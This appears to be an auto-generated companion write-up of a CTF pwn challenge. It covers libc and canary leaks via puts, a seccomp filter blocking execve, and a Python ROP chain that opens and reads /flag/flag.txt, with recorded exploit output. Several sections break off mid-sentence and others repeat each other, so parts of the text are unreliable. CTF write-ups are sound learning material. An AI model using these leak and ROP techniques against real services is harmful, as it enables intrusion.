# PWN#001 — stack leak, canary, seccomp-blocked ROP

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-54B74CF856486EE3`
> Repository: tinhatinh/Africa-battleCTF-2026-Qualifier
> Original path: PWN001.md
> Source: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/PWN001.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Africa BattleCTF 2026 Qualifier
**Difficulty:** 

## Description

The card reads PWN#001, 100 points, objective "Get a shell on the remote host and read the flag", service at {target_ip} 5000. Three artifacts are provided: the vault binary, libc.so.6 and ld-linux-x86-64.so.2. Two differences between the stated objective and the inspected service: vault is not the binary running on the remote. It differs in function addresses, in the number of imports, and the remote build contains seccomp setup code that the artifact does not. No interactive shell is possible. The remote binary installs its own seccomp filter with SECCOMP_RET_KILL for execve (59) and execveat (322). The flag was recovered by reading /flag/flag.txt through ROP, not by getting a shell.

## Concept

Triage on the artifact: Result: Type: EXEC (non-PIE), GNU_STACK... RW (NX on), GNU_RELRO covering the whole .got plus FLAGS: BIND_NOW (Full RELRO), and stack_chk_fail present. The symbol table is intact and includes a function named gadgets, the signature of a "hidden gadget" challenge: These instructions load a stack qword into rdi and return, while also clobbering rax: pop rax takes a value from the stack, xchg moves it into rdi, and ret takes the next qword as RIP. vuln() (artifact) has the structure that decides the whole attack: Offsets measured from the start of the buffer follow directly: canary = 72, saved rbp = 80, return address = 88. main calls vuln() in an endless loop, so a sing

## Objective

Reproduce the documented solution for PWN#001 — stack leak, canary, seccomp-blocked ROP and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Analysis
- Solution
- Solution (command 2)
- Result

## Tools

python, strings, file

## Phases

### analysis: Analysis

Triage on the artifact: Result: Type: EXEC (non-PIE), GNU_STACK... RW (NX on), GNU_RELRO covering the whole .got plus FLAGS: BIND_NOW (Full RELRO), and stack_chk_fail present. The symbol table is intact and includes a function named gadgets, the signature of a "hidden gadget" challenge: These instructions load a stack qword into rdi and return, while also clobbering rax: pop rax takes a value from the stack, xchg moves it into rdi, and ret takes the next qword as RIP. vuln() (artifact) has the s

```bash
file vault
readelf -hW vault | grep -E 'Type|Entry'
readelf -lW vault | grep -E 'GNU_STACK|GNU_RELRO'
readelf -dW vault | grep -E 'NOW'
```

**Expected:** 0x401205  58        pop rax
0x401206  48 97     xchg rdi, rax
0x401208  c3        ret
...
sub   rsp, 0x50                 ; buffer at rbp-0x50
mov   rax, fs:[0x28]
mov   [rbp-0x8], rax            ; canary at rbp-0x8
printf("Enter your name: ")
read(0, rbp-0x50, 0x49)          ; 73 byte
printf("Hello, ")
puts(rbp-0x50)                   ; prints up to the first null byte
printf("Leave a message ...")
read(0, rbp-0x50, 0x100)         ; 256 byte -> overflow
... canary check ... leave; ret

### exploitation: Solution

The whole chain fits inside the 256 bytes of the message read; the final script is getflag.py. Step 1 - Two leaks from the same bug. libc leak: send an 8-byte name with no newline. read returns 8 bytes, puts keeps printing the residue left on the stack and stops at a null byte. Position buf+8 holds the _IO_2_1_stdout_ pointer left behind by setup() (which calls setvbuf(stdin/stdout/stderr, NULL, _IONBF, 0)); 6 bytes print: base = leaked - 0x1e85c0 (the offset of _IO_2_1_stdout_ in libc.so.6). Ca

```python
chain = (g(POP_RAX, 1) + g(POP_RDI, 1) + g(POP_RSI, addr) + g(POP_RDX, length) +
         p64(libc + SYSCALL) + p64(MAIN_LOOP))
```

**Expected:** libc residue leak      b'\xc0\x85\x8c\x1f~\x7f'
stdout _IO_2_1_stdout_ 0x7f7e1f8c85c0
libc base              0x7f7e1f6e0000
...
canary leak raw        b7ea63e560954380a89efefd7f
canary                 00b7ea63e5609543
saved rbp              0x7ffdfe9ea880
...
lines [b'', b'\xfe\xae\x88\xb7\xc4\x7f', b'{6\x897\x05m\x1d\xe1', b'ZMARKER123', b'']
*** MAPPING FOUND: puts(L+0x58) hit marker at offset 232 -> buffer = L - 0x90
...
iter3 leak 1a0a59c347ef8120ca17eefe7f4141c91340 len 18
saved rbp slot   = 20ca17eefe7f4141
ret addr bytes   = c91340 -> partial value 0x4013c9
...
{ code=0x20, k=0 }          ; BPF_LD|BPF_W|BPF_ABS seccomp_data.nr
   { code=0x15, jt=2, k=0x3b } ; nr == 59  (execve)   -> KILL
   { code=0x15, jt=1, k=0x142} ; nr == 322 (execveat) -> KILL
   { code=0x06, k=0x7fff0000 } ; SECCOMP_RET_ALLOW
   { code=0x06, k=0x00000000 } ; SECCOMP_RET_KILL
...
00404060  2f 66 6c 61 67 2f 66 6c 61 67 2e 74 78 74 00 00   /flag/flag.txt..

### exploitation: Solution (command 2)

The whole chain fits inside the 256 bytes of the message read; the final script is getflag.py. Step 1 - Two leaks from the same bug. libc leak: send an 8-byte name with no newline. read returns 8 bytes, puts keeps printing the residue left on the stack and stops at a null byte. Position buf+8 holds the _IO_2_1_stdout_ pointer left behind by setup() (which calls setvbuf(stdin/stdout/stderr, NULL, _IONBF, 0)); 6 bytes print: base = leaked - 0x1e85c0 (the offset of _IO_2_1_stdout_ in libc.so.6). Ca

```python
out = L + 0x200
chain = (g(POP_RDI, AT_FDCWD) + g(POP_RSI, PATH_ADDR) + g(POP_RDX, O_RDONLY) +
         g(POP_RAX, SYS_OPENAT) + p64(libc + SYSCALL) +
         p64(XCHG_RDI_RAX) +
         g(POP_RSI, out) + g(POP_RDX, 0x100) + g(POP_RAX, SYS_READ) +
         p64(libc + SYSCALL) +
         g(POP_RDI, out) + p64(libc + OFF_PUTS))
payload = b'E' * 72 + canary + p64(L) + chain
```

**Expected:** libc residue leak      b'\xc0\x85\x8c\x1f~\x7f'
stdout _IO_2_1_stdout_ 0x7f7e1f8c85c0
libc base              0x7f7e1f6e0000
...
canary leak raw        b7ea63e560954380a89efefd7f
canary                 00b7ea63e5609543
saved rbp              0x7ffdfe9ea880
...
lines [b'', b'\xfe\xae\x88\xb7\xc4\x7f', b'{6\x897\x05m\x1d\xe1', b'ZMARKER123', b'']
*** MAPPING FOUND: puts(L+0x58) hit marker at offset 232 -> buffer = L - 0x90
...
iter3 leak 1a0a59c347ef8120ca17eefe7f4141c91340 len 18
saved rbp slot   = 20ca17eefe7f4141
ret addr bytes   = c91340 -> partial value 0x4013c9
...
{ code=0x20, k=0 }          ; BPF_LD|BPF_W|BPF_ABS seccomp_data.nr
   { code=0x15, jt=2, k=0x3b } ; nr == 59  (execve)   -> KILL
   { code=0x15, jt=1, k=0x142} ; nr == 322 (execveat) -> KILL
   { code=0x06, k=0x7fff0000 } ; SECCOMP_RET_ALLOW
   { code=0x06, k=0x00000000 } ; SECCOMP_RET_KILL
...
00404060  2f 66 6c 61 67 2f 66 6c 61 67 2e 74 78 74 00 00   /flag/flag.txt..

### analysis: Result

This flag was printed by the service (exploit-output.txt), not inferred; the observed wrapper is <REDACTED_FLAG>

```bash
python getflag.py
```

**Expected:** libc 0x7fbdd73bf000 canary 0090036e77cdd515 buffer 0x7ffeeb2aad00 out 0x7ffeeb2aaf90
payload len 248 (limit 256)
name step b'Hello, nRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRR\nLeave a message for the vault keeper: ' False
RAW RESPONSE b'Message received.\<REDACTED_FLAG>\n\n'
...
<REDACTED_FLAG>

### analysis: Reproduce

Requires: the service at {target_ip}:5000 still running (every .text address quoted here comes from the remote's memory dump, so nothing has to be rebuilt), Python 3, and libc.so.6 for offset comparison. The script performs three rounds: leak libc base (8 bytes, no newline) → leak the canary (73 bytes) → send the 248-byte chain openat("/flag/flag.txt") → xchg rdi,rax → read(fd, L+0x200, 0x100) → puts. The remote service is no longer available, so the exploit cannot be rerun. The recorded leak

```bash
cd pwn001
python getflag.py
```

**Expected:** 1613: 00000000001e85c0   224 OBJECT  GLOBAL DEFAULT   30 _IO_2_1_stdout_@@GLIBC_2.2.5
   237: 0000000000082060   540 FUNC    WEAK   DEFAULT   14 puts@@GLIBC_2.2.5

### analysis: Reproduce (command 2)

Requires: the service at {target_ip}:5000 still running (every .text address quoted here comes from the remote's memory dump, so nothing has to be rebuilt), Python 3, and libc.so.6 for offset comparison. The script performs three rounds: leak libc base (8 bytes, no newline) → leak the canary (73 bytes) → send the 248-byte chain openat("/flag/flag.txt") → xchg rdi,rax → read(fd, L+0x200, 0x100) → puts. The remote service is no longer available, so the exploit cannot be rerun. The recorded leak

```bash
readelf -sW libc.so.6 | grep -E '_IO_2_1_stdout_|puts|read@@'
sha256sum vault libc.so.6 ld-linux-x86-64.so.2
```

**Expected:** 1613: 00000000001e85c0   224 OBJECT  GLOBAL DEFAULT   30 _IO_2_1_stdout_@@GLIBC_2.2.5
   237: 0000000000082060   540 FUNC    WEAK   DEFAULT   14 puts@@GLIBC_2.2.5

## Source

- Repository: `tinhatinh/Africa-battleCTF-2026-Qualifier`
- Path: `PWN001.md`
- Commit: `aaf323c4d1b8c20fee00776090db5c59ca3c59aa`
- URL: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/PWN001.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
